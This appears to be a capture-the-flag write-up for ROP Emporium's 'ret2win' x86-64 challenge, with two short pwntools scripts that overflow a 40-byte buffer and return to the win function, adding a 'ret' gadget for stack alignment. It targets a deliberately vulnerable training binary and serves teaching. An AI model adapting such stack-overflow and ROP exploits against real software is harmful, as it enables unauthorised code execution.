---
title: "ret2win"
date: 2026-12-18
platform: "ropemporium.com"
category: "pwn"
difficulty: "Medium"
points: 50
arch: "x86-64"
format: "ELF"
time: "30 min"
minutes: 30
tags: ["ret2win", "rop", "stack alignment"]
class: ["Buffer overflow", "ROP"]
---
`file ret2win`
![screenshot](/img/crackmes/ret2win/0c66b2508bceb7db54a4c403e7d7fb09.png)

`checksec ret2win`
![screenshot](/img/crackmes/ret2win/2b55fb1ca9cd898afdcc1f3b967dcb89.png)

here is what the program outputs when we launch it:
![screenshot](/img/crackmes/ret2win/44a4117b3b27d1eaa4b10644a1cda464.png)

I did not inspect this program in ghidra due to the context being given to us quite literally, so I solved this challenge via purely `pwndbg`

First I launched the program and inspected all the functions within the binary with `info func`:

![screenshot](/img/crackmes/ret2win/a9d3f1fa71f22847f4933b63216fb221.png)

okay so `pwnme` and `ret2win` stand out, and after analyzing the `ret2win` function it is obvious that it is the one that prints the flag and the one that we actually need to jump to

I got the address of the function by `p ret2win`:

![screenshot](/img/crackmes/ret2win/340a39fedfcf32f07a0fcfc1748de89e.png)

so the script looked like this

```python
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/ret2win/ret2win')
p = process(elf.path)

payload = b'A' * 40
payload += p64(0x400756)

p.sendline(payload)
p.interactive()
```

and this is what it printed:
![screenshot](/img/crackmes/ret2win/afa4a474ebbaf1cc7e6fbaa620bbbbaf.png)

we successfully returned to the `ret2win` function, but no flag was printed out, after some research I found out that this wasnt the intended part of the challenge, but let's treat it as if it was

this is a pretty fix though, here is what the updated script looks like

```python
from pwn import *
context.binary = elf = ELF('./ret2win')

rop = ROP(elf)                                  # build a ROP object
ret = rop.find_gadget(['ret'])[0]               # finds a bare `ret`

payload  = b'A' * 40
payload += p64(ret)
payload += p64(elf.symbols['ret2win'])

p = process(elf.path)
p.sendline(payload)
p.interactive()
```

and here we get the flag:
![screenshot](/img/crackmes/ret2win/91d3253c08a81305def4923e70e52ba7.png)

flag won't be censored for this platform due to there not being an actual submission textfield

Also just an afterthought, since this is a first challenge of the entire website a small pointer for ROP, a gadget only affects what runs after it, its a small piece of advice but helps a lot
